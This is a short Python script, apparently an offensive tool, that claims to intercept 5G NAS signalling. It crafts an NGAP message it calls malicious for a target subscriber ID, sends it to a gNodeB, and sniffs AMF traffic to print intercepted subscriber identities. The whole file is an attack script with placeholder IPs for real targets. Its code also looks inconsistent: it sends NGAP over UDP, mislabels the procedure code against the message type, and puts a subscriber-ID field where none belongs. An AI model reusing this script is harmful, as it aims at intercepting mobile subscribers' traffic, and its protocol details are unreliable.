#!/usr/bin/env python3
"""
5G NAS Interception (Standalone Networks)
Author: Loay AbdelRazek (@sigploit)
"""

from scapy.all import *
from scapy.layers.inet import UDP
from scapy.contrib.ngap import NGAP, NGAP_PDUSessionResourceSetupRequest

class NAS5GInterceptor:
    def __init__(self, amf_ip, gnodeb_ip):
        self.amf_ip = amf_ip      # AMF (Access and Mobility Function)
        self.gnodeb_ip = gnodeb_ip  # gNodeB IP

    def intercept_nas(self, supi):
        """
        Intercept 5G NAS messages for a target SUPI.
        Args:
            supi (str): Target 5G subscriber ID (e.g., "imsi-123456789012345")
        """
        # Craft NGAP InitialUEMessage (NAS hijack)
        nas_pdu = NGAP(
            procedureCode=15,  # InitialUEMessage
            criticality="ignore",
            value=NGAP_PDUSessionResourceSetupRequest(
                supi=supi,
                pduSessionID=1
            )
        )

        # Send to gNodeB
        send(IP(dst=self.gnodeb_ip)/UDP()/nas_pdu, verbose=True)
        print(f"[+] Sent malicious NAS message for SUPI: {supi}")

    def sniff_nas(self):
        """Sniff 5G NAS traffic between UE and AMF."""
        sniff(
            filter=f"udp and host {self.amf_ip}",
            prn=self.parse_nas,
            store=0
        )

    def parse_nas(self, pkt):
        """Extract NAS messages."""
        if pkt.haslayer(NGAP):
            ngap = pkt[NGAP]
            if ngap.procedureCode == 15:  # InitialUEMessage
                print(f"[+] Intercepted NAS: SUPI={ngap.value.supi}")

if __name__ == "__main__":
    interceptor = NAS5GInterceptor(
        amf_ip="192.168.100.1",    # Replace with AMF IP
        gnodeb_ip="192.168.100.2"  # Replace with gNodeB IP
    )
    interceptor.intercept_nas("imsi-123456789012345")
    interceptor.sniff_nas()
